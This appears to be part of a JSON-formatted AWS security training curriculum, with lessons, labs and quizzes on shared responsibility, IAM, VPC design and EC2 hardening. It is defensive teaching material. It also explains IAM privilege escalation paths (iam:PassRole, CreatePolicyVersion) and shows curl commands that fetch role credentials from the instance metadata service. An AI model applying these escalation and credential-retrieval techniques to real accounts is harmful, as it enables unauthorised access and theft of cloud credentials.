        "With the CLI, run `aws account list-regions` (needs a recent AWS CLI v2) and compare it with the console.",
        "Run `aws ec2 describe-availability-zones --region ap-south-1` and record the AZ names and AZ IDs.",
        "Check whether you have any resources in unexpected Regions: in the console open Resource Explorer, or Billing > Bills, which lists charges by Region.",
        "Check the root user: IAM > Security recommendations should show MFA on root and no root access keys. Fix anything flagged.",
        "Open AWS Artifact > Reports and view the list of AWS compliance reports (do not download anything you do not need).",
        "Write a table of five services you use (for example EC2, RDS, S3, Lambda, IAM) with three columns: what AWS secures, what you secure, and one control you will configure."
      ],
      "verify": "You can list every enabled Region in your account, show the AZ ID for each Mumbai AZ, and your IAM security recommendations show no warnings for the root user."
    },
    "resources": [
      {
        "t": "Shared Responsibility Model",
        "u": "https://aws.amazon.com/compliance/shared-responsibility-model/",
        "k": "Docs",
        "free": true
      },
      {
        "t": "Regions and Availability Zones",
        "u": "https://aws.amazon.com/about-aws/global-infrastructure/regions_az/",
        "k": "Docs",
        "free": true
      },
      {
        "t": "Overview of AWS: Global infrastructure",
        "u": "https://docs.aws.amazon.com/whitepapers/latest/aws-overview/global-infrastructure.html",
        "k": "Docs",
        "free": true
      },
      {
        "t": "AWS Fault Isolation Boundaries whitepaper",
        "u": "https://docs.aws.amazon.com/whitepapers/latest/aws-fault-isolation-boundaries/abstract-and-introduction.html",
        "k": "Docs",
        "free": true
      },
      {
        "t": "Enable or disable AWS Regions in your account",
        "u": "https://docs.aws.amazon.com/accounts/latest/reference/manage-acct-regions.html",
        "k": "Docs",
        "free": true
      },
      {
        "t": "AWS Cloud Practitioner Essentials (Skill Builder)",
        "u": "https://explore.skillbuilder.aws/learn/course/external/view/elearning/134/aws-cloud-practitioner-essentials",
        "k": "Course",
        "free": true
      }
    ],
    "check": [
      {
        "q": "Under the shared responsibility model, who patches the OS on EC2, RDS and Lambda?",
        "a": "For EC2 the customer patches the guest operating system. For RDS, AWS patches the underlying OS and the database engine during maintenance windows, though the customer chooses versions and windows. For Lambda, AWS manages the runtime environment and OS, while the customer is responsible for their code and its dependencies. Identity, data and configuration stay the customer's in all three."
      },
      {
        "q": "Why should GuardDuty and Config be enabled in Regions you do not use?",
        "a": "These services are regional, so a Region where they are off is a blind spot. Attackers with stolen credentials often launch crypto-mining instances in Regions the victim never looks at. Either enable detection everywhere or block unused Regions with a service control policy, ideally both."
      },
      {
        "q": "A customer in India says their data must stay in India. How does AWS help, and what must you still do?",
        "a": "AWS keeps data in the Region you choose, and there are Mumbai and Hyderabad Regions. But we must make sure every copy stays there: backups, cross-Region replication, CloudFront logs, analytics exports and third-party tools. I would deny other Regions with an SCP where possible and check that each service used is available in-country before designing."
      },
      {
        "q": "Why use many AWS accounts instead of one?",
        "a": "An account is a hard isolation boundary, so separating production, development, logs and security tooling limits the blast radius of a compromise or mistake. It also makes permissions and billing simpler, because access to production can be restricted to few people. Organizations and SCPs then apply guardrails across all accounts."
      },
      {
        "q": "What makes the root user special and how should it be protected?",
        "a": "Root has unrestricted access to the account and IAM policies in the account cannot restrict it, though SCPs in an organisation can limit member accounts' root users. It should have phishing-resistant MFA, no access keys, a strong unique password on a monitored email, and be used only for the few tasks that require it. Any root sign-in should trigger an alert."
      }
    ]
  },
  "a-iam": {
    "bg": "AWS Identity and Access Management (IAM) launched in 2010 so that customers could stop sharing the one root login and give each person and program its own identity and permissions. In the cloud, identity replaced the network perimeter as the main security boundary: every action is an API call, and IAM decides whether it is allowed. Most serious cloud breaches involve identity, such as leaked access keys, over-permissive roles or a server role stolen through an application bug, as in the 2019 Capital One breach. This topic covers the building blocks; the AWS security phase goes deeper into policy evaluation, SCPs and permissions boundaries.",
    "explain": [
      "IAM answers one question for every AWS API call: is this **principal** allowed to perform this **action** on this **resource** under these **conditions**? Everything else is detail around that sentence.",
      {
        "h": "Principals: users, groups and roles"
      },
      "An **IAM user** is a long-lived identity with a console password and/or access keys. A **group** is a collection of users that share policies; groups cannot sign in themselves. An **IAM role** is an identity with permissions but no permanent credentials: a trusted entity **assumes** it and receives temporary credentials from AWS Security Token Service (STS) that expire, by default after one hour.",
      "Roles are the modern default. EC2 instances, Lambda functions and ECS tasks use roles. People should sign in through **IAM Identity Center** (previously called AWS SSO), which gives them temporary role credentials in each account from a central directory. Pipelines use roles through OIDC federation. Long-term IAM user access keys should be rare, rotated and monitored, because they are the credential most often leaked.",
      {
        "h": "Policies"
      },
      "A policy is a JSON document of statements. Each statement has an `Effect` (Allow or Deny), `Action` (API operations such as `s3:GetObject`), `Resource` (ARNs it applies to) and optionally a `Condition`.",
      {
        "code": "{\n  \"Version\": \"2012-10-17\",\n  \"Statement\": [\n    {\n      \"Sid\": \"ReadReports\",\n      \"Effect\": \"Allow\",\n      \"Action\": [\"s3:GetObject\", \"s3:ListBucket\"],\n      \"Resource\": [\n        \"arn:aws:s3:::acme-reports\",\n        \"arn:aws:s3:::acme-reports/*\"\n      ],\n      \"Condition\": {\"Bool\": {\"aws:SecureTransport\": \"true\"}}\n    }\n  ]\n}",
        "lang": "json"
      },
      "Note the two resource lines: `ListBucket` acts on the bucket ARN while `GetObject` acts on object ARNs ending `/*`. Getting this wrong is a classic reason for unexpected AccessDenied errors.",
      "Policy types you meet first:",
      {
        "ul": [
          "**Identity-based policies** attach to a user, group or role. They can be AWS managed (written by AWS, like `ReadOnlyAccess`), customer managed (yours, reusable) or inline (embedded in one identity).",
          "**Resource-based policies** attach to a resource such as an S3 bucket, KMS key or SQS queue and name a `Principal`, which can be in another account.",
          "**Trust policies** are the resource-based policy on a role saying who may assume it."
        ]
      },
      {
        "code": "{\n  \"Version\": \"2012-10-17\",\n  \"Statement\": [{\n    \"Effect\": \"Allow\",\n    \"Principal\": {\"Service\": \"ec2.amazonaws.com\"},\n    \"Action\": \"sts:AssumeRole\"\n  }]\n}",
        "lang": "json"
      },
      "Conditions make policies precise. Useful global condition keys include `aws:SourceIp` (caller's IP range), `aws:MultiFactorAuthPresent` (the session used MFA), `aws:PrincipalOrgID` (the caller belongs to your AWS organisation) and `aws:RequestedRegion`. Tags can also drive access: a condition comparing `aws:PrincipalTag/team` with `aws:ResourceTag/team` lets one policy serve many teams. This is called attribute-based access control (ABAC), and it scales better than writing a new policy for every project.",
      {
        "h": "How a request is decided (the basics)"
      },
      "Everything starts as an implicit deny. An explicit `Allow` in an applicable policy grants access, and an explicit `Deny` anywhere always wins over any Allow. Within one account, an Allow in either the identity policy or the resource policy is enough; for cross-account access, both sides normally have to allow. Further layers (SCPs, permissions boundaries, session policies) can only take permissions away, which is covered in the IAM deep dive later.",
      {
        "h": "Security angle: how IAM gets abused"
      },
      {
        "ul": [
          "Leaked access keys used from an attacker's laptop, often to list everything (`aws sts get-caller-identity`, then enumeration).",
          "Wildcards like `\"Action\": \"*\"`, `\"Resource\": \"*\"` or `s3:*` granting far more than needed.",
          "**Privilege escalation**: a principal allowed `iam:PassRole` plus `ec2:RunInstances` can launch an instance with a more powerful role; one allowed `iam:CreatePolicyVersion` or `iam:AttachUserPolicy` can grant itself admin.",
          "Trust policies that let any AWS account (`\"AWS\": \"*\"`) assume a role.",
          "Stale users and keys nobody owns."
        ]
      },
      "Tools that help: IAM Access Analyzer (finds resources shared outside your account, validates policies and can generate least-privilege policies from CloudTrail activity), last-accessed information in the IAM console (shows which services a role never uses), the IAM policy simulator, and the credential report. Open-source tools such as Cloudsplaining and PMapper find risky permissions and escalation paths. AI assistants are good at explaining a long policy in plain English, but verify with the simulator or Access Analyzer before trusting a conclusion.",
      {
        "h": "Common mistakes"
      },
      "Using the root user or an admin IAM user for daily work. Attaching `AdministratorAccess` to an application role to get it working. Creating access keys for people when Identity Center would do. Forgetting MFA. Granting `iam:PassRole` on `*`. Writing least-privilege policies once and never reviewing them as the application changes."
    ],
    "terms": [
      [
        "Principal",
        "The identity making a request: a user, a role session, an AWS service or a federated user."
      ],
      [
        "IAM user / group",
        "A user is a long-lived identity in one account with its own password and/or access keys; a group is a set of users sharing attached policies, and cannot sign in itself."
      ],
      [
        "ABAC",
        "Attribute-based access control: granting access by comparing tags on the caller and the resource in policy conditions."
      ],
      [
        "IAM role",
        "An identity with permissions but no permanent credentials, assumed to get temporary credentials."
      ],
      [
        "STS",
        "AWS Security Token Service, which issues temporary credentials when a role is assumed."
      ],
      [
        "Access key",
        "A long-term credential pair (access key id starting AKIA, plus secret key) used for API calls by an IAM user."
      ],
      [
        "IAM Identity Center",
        "The AWS service (formerly AWS SSO) for central workforce sign-in that gives people temporary access to many accounts."
      ],
      [
        "ARN",
        "Amazon Resource Name, the unique identifier of an AWS resource, for example arn:aws:s3:::acme-reports."
      ],
      [
        "Identity-based policy",
        "A permissions policy attached to a user, group or role."
      ],
      [
        "Resource-based policy",
        "A policy attached to a resource, such as a bucket policy, that names which principals may use it."
      ],
      [
        "Trust policy",
        "The resource-based policy on a role that defines who may assume it."
      ],
      [
        "Implicit / explicit deny",
        "Implicit deny is the default when nothing allows an action; explicit deny is a Deny statement, which always overrides Allow."
      ],
      [
        "iam:PassRole",
        "The permission to hand a role to an AWS service, such as giving an EC2 instance a role; a common privilege escalation path."
      ],
      [
        "IAM Access Analyzer",
        "An AWS feature that finds external access to your resources, checks policies and helps generate least-privilege policies."
      ],
      [
        "Credential report",
        "A downloadable CSV listing all IAM users and the status of their passwords, keys and MFA."
      ]
    ],
    "lab": {
      "title": "Least privilege with roles, groups and Access Analyzer",
      "cost": "Free",
      "steps": [
        "In your own account, enable IAM Identity Center (IAM Identity Center console > Enable) and create a user for yourself with the `AdministratorAccess` permission set for admin tasks and a `ReadOnlyAccess` set for daily browsing. Sign in through the access portal from now on.",
        "Create an S3 bucket `yourname-iam-lab` and upload a text file.",
        "Create a customer managed policy like the example above for that bucket only, and a role that EC2 can assume with that policy attached.",
        "Use the IAM policy simulator (IAM console > Policies > your policy > Simulate, or policysim.aws.amazon.com) to test `s3:GetObject` on your bucket (allowed) and on another bucket and `s3:DeleteObject` (denied).",
        "Download the credential report (IAM > Credential report) and check for users without MFA or with old keys.",
        "In IAM Access Analyzer, create a free external access analyzer for the account and review any findings.",
        "Add a statement to a test policy with `\"Action\": \"iam:*\"` and look at the security warnings policy validation shows in the editor; then remove it.",
        "Delete the role, policy and bucket when finished."
      ],
      "verify": "The simulator shows allowed for GetObject on your bucket and implicitly denied for the other actions, and your daily console sessions come from the Identity Center access portal rather than an IAM user."
    },
    "resources": [
      {
        "t": "What is IAM?",
        "u": "https://docs.aws.amazon.com/IAM/latest/UserGuide/introduction.html",
        "k": "Docs",
        "free": true
      },
      {
        "t": "Security best practices in IAM",
        "u": "https://docs.aws.amazon.com/IAM/latest/UserGuide/best-practices.html",
        "k": "Docs",
        "free": true
      },
      {
        "t": "IAM JSON policy element reference",
        "u": "https://docs.aws.amazon.com/IAM/latest/UserGuide/reference_policies_elements.html",
        "k": "Docs",
        "free": true
      },
      {
        "t": "IAM roles",
        "u": "https://docs.aws.amazon.com/IAM/latest/UserGuide/id_roles.html",
        "k": "Docs",
        "free": true
      },
      {
        "t": "What is IAM Identity Center?",
        "u": "https://docs.aws.amazon.com/singlesignon/latest/userguide/what-is.html",
        "k": "Docs",
        "free": true
      },
      {
        "t": "Refine permissions using last accessed information",
        "u": "https://docs.aws.amazon.com/IAM/latest/UserGuide/access_policies_access-advisor.html",
        "k": "Docs",
        "free": true
      },
      {
        "t": "flAWS.cloud",
        "u": "http://flaws.cloud/",
        "k": "Lab",
        "free": true
      }
    ],
    "check": [
      {
        "q": "What is the difference between an IAM user and an IAM role, and when would you use each?",
        "a": "A user has long-term credentials tied to one identity, while a role has no permanent credentials and is assumed to get temporary ones from STS. Roles should be used for workloads (EC2, Lambda, ECS), cross-account access and CI/CD, and people should get roles through IAM Identity Center. IAM users are now mainly for rare cases such as a third-party tool that cannot use roles, and their keys should be rotated and monitored."
      },
      {
        "q": "A policy allows s3:ListBucket and s3:GetObject on arn:aws:s3:::reports/* but listing fails. Why?",
        "a": "ListBucket is a bucket-level action, so it must be granted on the bucket ARN arn:aws:s3:::reports, not on the objects ARN with /*. The policy needs both resources: the bucket ARN for listing and the /* ARN for reading objects."
      },
      {
        "q": "Explain how iam:PassRole can be used for privilege escalation.",
        "a": "PassRole lets a principal attach a role to a service. If a low-privilege user can run EC2 instances or create Lambda functions and pass any role, they can launch compute with an admin role and then use that compute's credentials to do anything the role can. The fix is to restrict PassRole to specific role ARNs and use the iam:PassedToService condition."
      },
      {
        "q": "If one policy allows an action and another explicitly denies it, what happens?",
        "a": "The request is denied, because an explicit deny always overrides any allow. If no policy allows the action at all, it is also denied, by implicit deny."
      },
      {
        "q": "You find an IAM user with AdministratorAccess and an access key last used 300 days ago. What do you do?",
        "a": "I find the owner and purpose from tags, CloudTrail and the team. If it is unused, I deactivate the key first (reversible), watch for breakage, then delete the key and user. If it is needed, I replace it with a role with least privilege, using Access Analyzer policy generation and last-accessed data. I also check CloudTrail for any suspicious past use of the key."
      },
      {
        "q": "How does IAM Access Analyzer help with least privilege?",
        "a": "It finds resources like buckets, KMS keys and roles that are shared with principals outside your account or organisation, validates policies for errors and risky patterns, and can generate a policy from a role's actual CloudTrail activity. With last-accessed data it lets you remove permissions a role never uses, moving from broad to minimal access based on evidence."
      }
    ]
  },
  "a-vpc": {
    "bg": "Amazon Virtual Private Cloud (VPC) arrived in 2009 so customers could run EC2 in their own private, isolated network with their own IP ranges, subnets and routing, instead of the original flat shared network (EC2-Classic, now retired). A VPC is a software-defined version of the networks you already operate: subnets, route tables, gateways and firewalls, but configured through APIs. Network mistakes such as a database in a public subnet or a security group open to the world are among the most common cloud findings. With your NOC background this is home ground; this topic adds the AWS-specific behaviour and the security design patterns you will build in this phase's 3-tier project.",
    "explain": [
      "A VPC lives in one Region and spans all its AZs. You give it an IPv4 CIDR block (for example `10.0.0.0/16`) and optionally IPv6. Inside it you create **subnets**, each in exactly one AZ.",
      {
        "h": "Subnets, route tables and gateways"
      },
      "Every subnet is associated with a **route table**. Whether a subnet is public or private is decided only by its routes:",
      {
        "ul": [
          "A **public subnet** has a route `0.0.0.0/0` to an **internet gateway** (IGW). Instances there with a public IP can be reached from the internet if security rules allow.",
          "A **private subnet** has no route to an IGW. For outbound-only internet access (for example to download patches) it routes `0.0.0.0/0` to a **NAT gateway** that sits in a public subnet. Inbound connections from the internet cannot start through a NAT gateway.",
          "An **isolated subnet** has no internet route at all, the right place for databases."
        ]
      },
      "Every route table has a `local` route for the VPC CIDR, so all subnets in a VPC can reach each other at the routing level; isolation inside the VPC comes from security groups and network ACLs, not routing. NAT gateways are charged per hour and per GB processed even on the free tier, so in labs create one only when needed and delete it after; check the VPC pricing page for current rates.",
      {
        "h": "Security groups and network ACLs"
      },
      "A **security group** (SG) is a stateful firewall attached to network interfaces (ENIs). It has only allow rules; if a request is allowed in, the response is allowed out automatically. A powerful feature is that an SG rule's source can be **another security group** instead of an IP range, so you can say \"the app tier accepts port 8080 only from the load balancer's SG\" without tracking IP addresses.",
      "A **network ACL** (NACL) is a stateless filter on the subnet boundary. It has numbered allow and deny rules evaluated in order, and because it is stateless you must allow return traffic on the ephemeral ports (1024-65535) explicitly. Most designs keep NACLs simple and do the real work in SGs, using NACLs for broad denies such as blocking a known bad range.",
      {
        "code": "# 3-tier security group chain\nalb-sg : inbound 443 from 0.0.0.0/0\napp-sg : inbound 8080 from alb-sg\ndb-sg  : inbound 5432 from app-sg\n\naws ec2 authorize-security-group-ingress --group-id sg-0db111 \\\n  --protocol tcp --port 5432 --source-group sg-0app222",
        "lang": "text"
      },
      {
        "h": "Private connectivity"
      },
      "Traffic from a private subnet to AWS services such as S3 normally goes through the NAT gateway to the public endpoint. **VPC endpoints** keep it on the AWS network instead:",
      {
        "ul": [
          "**Gateway endpoints** (only S3 and DynamoDB) are free and work by adding a route to the route table.",
          "**Interface endpoints** (AWS PrivateLink) place an ENI with a private IP in your subnet for many services, such as Secrets Manager, STS or ECR; they are billed hourly and per GB.",
          "**Endpoint policies** restrict what can be done through the endpoint, for example only your organisation's buckets, which helps stop data being copied out to an attacker's bucket."
        ]
      },
      "To connect networks: **VPC peering** links two VPCs one-to-one (not transitive), **Transit Gateway** is a hub joining many VPCs and on-premises networks, and **Site-to-Site VPN** or **Direct Connect** link your data centre. CIDR ranges must not overlap if you ever want to connect them, so plan addresses early.",
      {
        "h": "Seeing traffic"
      },
      "**VPC Flow Logs** record accepted and rejected flows (the 5-tuple, bytes, action) for a VPC, subnet or ENI, to CloudWatch Logs or S3. They do not contain packet contents. **Reachability Analyzer** proves whether a path between two resources is open and which rule allows or blocks it, without sending traffic. **Traffic Mirroring** copies real packets to an inspection appliance when you need full capture. Route 53 Resolver query logs show DNS lookups.",
      {
        "code": "2 123456789012 eni-0abc 203.0.113.50 10.0.1.25 51544 22 6 3 180 1700000000 1700000060 REJECT OK",
        "lang": "text"
      },
      "That flow log line shows an internet address trying SSH (port 22, protocol 6 = TCP) and being rejected; hundreds of these is normal internet background scanning, while an ACCEPT would deserve a closer look.",
      {
        "h": "Common mistakes"
      },
      "Placing databases or app servers in public subnets. Security groups with `0.0.0.0/0` on SSH, RDP or database ports. Using the default VPC for production (its subnets are all public by default). Overlapping CIDRs that block later peering. Single-AZ designs. Not enabling flow logs, so there is no evidence when an incident happens. AWS Network Firewall, Security Hub controls and third-party tools such as Prowler flag most of these automatically; AI assistants can help you read a flow log or a route table, but Reachability Analyzer gives the authoritative answer."
    ],
    "terms": [
      [
        "VPC",
        "Virtual Private Cloud: your own isolated virtual network in one AWS Region."
      ],
      [
        "Subnet",
        "A range of IP addresses within a VPC, placed in exactly one Availability Zone."
      ],
      [
        "Route table",
        "A set of rules saying where traffic for each destination CIDR should be sent."
      ],
      [
        "Internet gateway (IGW)",
        "The VPC component that allows traffic between public subnets and the internet."
      ],
      [
        "NAT gateway",
        "A managed service that lets private-subnet resources start outbound internet connections while blocking inbound ones."
      ],
      [
        "ENI",
        "Elastic network interface: a virtual network card with private IPs and security groups attached."
      ],
      [
        "Security group",
        "A stateful, allow-only firewall attached to network interfaces."
      ],
      [
        "Network ACL",
        "A stateless subnet-level filter with ordered allow and deny rules."
      ],
      [
        "Stateful / stateless",
        "A stateful firewall remembers connections and allows replies automatically; a stateless one checks every packet independently."
      ],
      [
        "Ephemeral ports",
        "Temporary high-numbered ports a client uses for its side of a connection, which stateless rules must allow for replies."
      ],
      [
        "VPC endpoint",
        "A private connection from a VPC to an AWS service without going through the internet; gateway or interface type."
      ],
      [
        "AWS PrivateLink",
        "The technology behind interface endpoints, exposing services through private IPs in your subnets."
      ],
      [
        "Transit Gateway",
        "A regional hub that connects many VPCs and on-premises networks."
      ],
      [
        "VPC Flow Logs",
        "Records of the IP traffic flows to and from network interfaces, without packet contents."
      ],
      [
        "Reachability Analyzer",
        "A tool that analyses configuration to show whether a network path between two resources is open."
      ]
    ],
    "lab": {
      "title": "Build a 3-tier VPC and prove the paths",
      "cost": "Free tier",
      "steps": [
        "In VPC console > Create VPC, choose 'VPC and more': CIDR `10.0.0.0/16`, 2 AZs, 2 public and 4 private subnets, NAT gateways: None, VPC endpoints: S3 Gateway. Review the diagram it draws.",
        "Rename the private subnets so two are 'app' and two are 'db', and check that their route tables have no `0.0.0.0/0` route.",
        "Create three security groups chained as in the example: alb-sg (443 from anywhere), app-sg (8080 from alb-sg), db-sg (5432 from app-sg).",
        "Enable a VPC flow log for the whole VPC to a new CloudWatch Logs group (Actions > Create flow log), all traffic.",
        "Launch one free-tier instance in a public subnet with an SG allowing SSH only from your IP, and one in an app subnet with app-sg.",
        "Use Reachability Analyzer to test public instance to app instance on port 8080 (expect not reachable, since the source is not alb-sg) and explain the result. Each analysis has a small charge; check the pricing page and run only a couple.",
        "Wait 10 minutes and read the flow log group for REJECT entries.",
        "Terminate the instances, delete the flow log and log group, and delete the VPC (which removes subnets, route tables and the endpoint)."
      ],
      "verify": "The db subnets' route tables have only the local route and the S3 endpoint route, Reachability Analyzer names the security group that blocks the path, and your flow log group shows REJECT records."
    },
    "resources": [
      {
        "t": "What is Amazon VPC?",
        "u": "https://docs.aws.amazon.com/vpc/latest/userguide/what-is-amazon-vpc.html",
        "k": "Docs",
        "free": true
      },
      {
        "t": "Control traffic to your AWS resources using security groups",
        "u": "https://docs.aws.amazon.com/vpc/latest/userguide/vpc-security-groups.html",
        "k": "Docs",
        "free": true
      },
      {
        "t": "Control subnet traffic with network access control lists",
        "u": "https://docs.aws.amazon.com/vpc/latest/userguide/vpc-network-acls.html",
        "k": "Docs",
        "free": true
      },
      {
        "t": "NAT gateways",
        "u": "https://docs.aws.amazon.com/vpc/latest/userguide/vpc-nat-gateway.html",
        "k": "Docs",
        "free": true
      },
      {
        "t": "Gateway endpoints for Amazon S3",
        "u": "https://docs.aws.amazon.com/vpc/latest/privatelink/vpc-endpoints-s3.html",
        "k": "Docs",
        "free": true
      },
      {
        "t": "Logging IP traffic using VPC Flow Logs",
        "u": "https://docs.aws.amazon.com/vpc/latest/userguide/flow-logs.html",
        "k": "Docs",
        "free": true
      },
      {
        "t": "What is Reachability Analyzer?",
        "u": "https://docs.aws.amazon.com/vpc/latest/reachability/what-is-reachability-analyzer.html",
        "k": "Docs",
        "free": true
      }
    ],
    "check": [
      {
        "q": "What makes a subnet public?",
        "a": "Only its route table: a subnet is public if its route table sends 0.0.0.0/0 (or ::/0) to an internet gateway. An instance there also needs a public IP to be reached, and security groups and NACLs must allow the traffic. Subnet names and tags mean nothing to AWS."
      },
      {
        "q": "Compare security groups and network ACLs.",
        "a": "Security groups attach to network interfaces, are stateful and have only allow rules, and can reference other security groups as sources. NACLs attach to subnets, are stateless, have ordered allow and deny rules, and need explicit rules for return traffic. Use SGs for fine-grained access between tiers and NACLs for coarse subnet-level denies."
      },
      {
        "q": "Design network access for a web app with a load balancer, app servers and a PostgreSQL database.",
        "a": "Put the ALB in public subnets across two AZs with an SG allowing 443 from the internet. Put app servers in private subnets with an SG allowing the app port only from the ALB's SG, and outbound through a NAT gateway or VPC endpoints. Put the database in isolated subnets with an SG allowing 5432 only from the app SG, and enable flow logs. No instance needs a public IP, and admin access uses Session Manager."
      },
      {
        "q": "Your private app servers download from S3 through a NAT gateway and the bill is high. What do you change and what is the security benefit?",
        "a": "Add a free S3 gateway endpoint and its route to the private route tables, so S3 traffic stays on the AWS network and stops passing through the NAT. For security, an endpoint policy can restrict access to only your organisation's buckets, and bucket policies can require that requests come through that endpoint using aws:SourceVpce."
      },
      {
        "q": "Flow logs show thousands of REJECTs on port 22 from random IPs and one ACCEPT on port 5432 from an internet IP. What worries you?",
        "a": "The REJECTs are normal internet scanning being blocked. The ACCEPT on 5432 from the internet means a database port is reachable publicly, so I would immediately find which ENI and security group allowed it, restrict it, and check database logs for logins from that IP. I would also look for how the rule got there, for example a recent change in CloudTrail."
      }
    ]
  },
  "a-compute": {
    "bg": "Amazon EC2 (Elastic Compute Cloud) launched in 2006 and made virtual servers available by API in minutes. Auto Scaling and Elastic Load Balancing followed so applications could grow, shrink and survive the loss of a server or an Availability Zone without human action. EC2 instances are also the classic target in cloud attacks: an internet-facing app with a vulnerability, an open SSH port, or a server-side request forgery (SSRF) bug that steals the instance role's credentials from the metadata service, as happened in the 2019 Capital One breach. Securing compute means securing the image, the network path, the role and the way people log in.",
    "explain": [
      "This topic builds on the Linux topic (hardening the OS) and the VPC topic (where instances sit). Here the focus is on the AWS layer around the OS.",
      {
        "h": "EC2 building blocks"
      },
      "An instance is launched from an **AMI** (Amazon Machine Image), a template of the root disk plus settings. You choose an instance type (CPU and memory), a subnet, security groups, a key pair for SSH, an **instance profile** (the container that passes an IAM role to the instance) and optional **user data**, a script run at first boot. Modern instances run on the AWS Nitro System, which moves virtualisation work to dedicated hardware and gives strong isolation between instances on the same host.",
      "Security points for each piece:",
      {
        "ul": [
          "AMI: use official or your own hardened images (built with EC2 Image Builder or Packer). Community AMIs can contain malware or backdoors. Do not make your AMIs public by accident; AWS can block public sharing of AMIs at account level.",
          "User data: it is readable by anyone who can describe the instance and from inside it via metadata, so never put passwords or keys in it.",
          "Key pairs: prefer no SSH key at all and use Session Manager instead.",
          "EBS volumes: turn on EBS encryption by default for the Region (covered in the storage topic)."
        ]
      },
      {
        "h": "The instance metadata service and IMDSv2"
      },
      "Every instance can query a link-local address, `169.254.169.254`, to learn about itself and to get **temporary credentials for its IAM role**. Any process on the instance can read them, and so can an attacker who tricks the application into making requests for them. With the original **IMDSv1**, a simple GET request was enough, so an SSRF bug in a web app could leak the role's keys. **IMDSv2** requires a session token obtained with a PUT request that carries a special header, which most SSRF bugs cannot do; it also sets a low hop limit so containers behind extra network hops cannot reach it by default.",
      {
        "code": "# IMDSv2 from inside the instance\nTOKEN=$(curl -sX PUT http://169.254.169.254/latest/api/token \\\n  -H 'X-aws-ec2-metadata-token-ttl-seconds: 300')\ncurl -s -H \"X-aws-ec2-metadata-token: $TOKEN\" \\\n  http://169.254.169.254/latest/meta-data/iam/security-credentials/\n\n# Require IMDSv2 on an existing instance\naws ec2 modify-instance-metadata-options --instance-id i-0abc123 \\\n  --http-tokens required --http-put-response-hop-limit 1",
        "lang": "bash"
      },
      "Require IMDSv2 on all instances, set it as the account default for new launches, and keep instance roles least-privilege so that stolen credentials are worth little. GuardDuty can detect instance credentials being used from outside AWS.",
      {
        "h": "Logging in without open ports"
      },
      "AWS Systems Manager **Session Manager** gives a browser or CLI shell to an instance through the SSM agent, which connects outbound to AWS. No inbound port 22, no bastion host, no SSH keys to manage; access is controlled by IAM and every session can be logged to S3 or CloudWatch. **EC2 Instance Connect** is another option that pushes a short-lived SSH key. For private instances without NAT, Session Manager needs interface endpoints for `ssm`, `ssmmessages` and `ec2messages`.",
      {
        "h": "Auto Scaling and load balancers"
      },
      "An **Auto Scaling group** (ASG) keeps a desired number of instances running from a **launch template**, replaces unhealthy ones and scales on metrics. Because instances are replaced, any manual fix on a running server is lost; security settings must live in the launch template and AMI. That property is also a defence: you can patch by rolling out a new AMI, and you can treat servers as disposable.",
      "Elastic Load Balancing has three main types: the **Application Load Balancer** (ALB, layer 7, HTTP/HTTPS, path and host routing), the **Network Load Balancer** (NLB, layer 4, TCP/UDP/TLS, very high throughput, static IPs) and the **Gateway Load Balancer** (for inserting third-party firewall appliances). Security features of the ALB: TLS termination with ACM certificates and a security policy that sets minimum TLS versions, HTTP-to-HTTPS redirects, integration with AWS WAF, authentication through OIDC or Cognito, access logs, and an option to drop invalid header fields. Instances behind it accept traffic only from the ALB's security group.",
      {
        "h": "Common mistakes"
      },
      "Instances with public IPs and SSH open to the world. Roles with broad permissions on web servers. IMDSv1 still allowed. Secrets in user data or baked into AMIs. No patching process, or patching by hand on servers an ASG will replace. Old TLS policies on load balancers. Amazon Inspector scans EC2 for software vulnerabilities and network exposure, and the Security Hub foundational best practices standard checks IMDSv2 and public IPs; in labs, CloudGoat and flAWS 2 let you practise the attacker side."
    ],
    "terms": [
      [
        "EC2 instance",
        "A virtual server running in AWS."
      ],
      [
        "AMI",
        "Amazon Machine Image: a template containing the root disk and launch settings for instances."
      ],
      [
        "Instance profile",
        "A container that attaches an IAM role to an EC2 instance so it gets temporary credentials."
      ],
      [
        "User data",
        "A script or data passed at launch, usually run at first boot; not a safe place for secrets."
      ],
      [
        "Nitro System",
        "AWS's hardware and lightweight hypervisor platform that isolates instances and offloads networking and storage."
      ],
      [
        "Instance Metadata Service (IMDS)",
        "An endpoint at 169.254.169.254 that gives an instance information about itself and its role credentials."
      ],
      [
        "IMDSv2",
        "The session-token version of IMDS that requires a PUT request first, blocking most SSRF credential theft."
      ],
      [
        "SSRF",
        "Server-side request forgery: tricking a server into making HTTP requests the attacker chooses, such as to the metadata service."
      ],
      [
        "Hop limit",
        "The number of network hops an IMDSv2 token response can travel; 1 keeps it on the instance itself."
      ],
      [
        "Session Manager",
        "A Systems Manager feature giving shell access through an outbound agent, with IAM control and logging, and no inbound ports."
      ],
      [
        "Bastion host",
        "A hardened jump server in a public subnet used to reach private instances; Session Manager often replaces it."
      ],
      [
        "Auto Scaling group",
        "A group of instances that AWS keeps at a desired size, replacing unhealthy ones and scaling on demand."
      ],
      [
        "Launch template",
        "A saved set of launch settings (AMI, type, network, role, user data) used by Auto Scaling."
      ],
      [
        "ALB / NLB",
        "Application Load Balancer for HTTP/HTTPS at layer 7; Network Load Balancer for TCP/UDP/TLS at layer 4."
      ],
      [
        "TLS termination",
        "Decrypting HTTPS at the load balancer, which then forwards to targets, optionally re-encrypting."
      ]
    ],
    "lab": {
      "title": "A private instance with no SSH, IMDSv2 and an ALB",
      "cost": "A few dollars; delete after",
      "steps": [
        "Create an IAM role for EC2 with only the `AmazonSSMManagedInstanceCore` managed policy.",
        "Launch a free-tier Amazon Linux 2023 instance with that role, no key pair, a security group with no inbound rules, and under Advanced details set Metadata version to 'V2 only (token required)'. Put user data that runs `dnf install -y nginx && systemctl enable --now nginx`.",
        "Connect through Systems Manager > Session Manager > Start session (or `aws ssm start-session --target i-...`), and confirm you have a shell with no port 22 open.",
        "Inside the session, try `curl http://169.254.169.254/latest/meta-data/` (fails with 401) and then the IMDSv2 token commands from the explanation (succeeds).",
        "Create an Application Load Balancer in two public subnets with an alb-sg allowing 80 from anywhere, a target group with the instance, and change the instance SG to allow 80 only from alb-sg. ALBs are billed per hour even when idle, so this step costs a little; check the pricing page.",
        "Browse to the ALB DNS name and see the nginx page; try the instance's public IP directly (if it has one) and see it time out.",
        "Delete the ALB and target group, then terminate the instance."
      ],
      "verify": "Session Manager gives you a shell while the security group has no inbound SSH rule, the IMDSv1 request returns 401, and the site loads only through the ALB."
    },
    "resources": [
      {
        "t": "Amazon EC2 instances (concepts)",
        "u": "https://docs.aws.amazon.com/AWSEC2/latest/UserGuide/concepts.html",
        "k": "Docs",
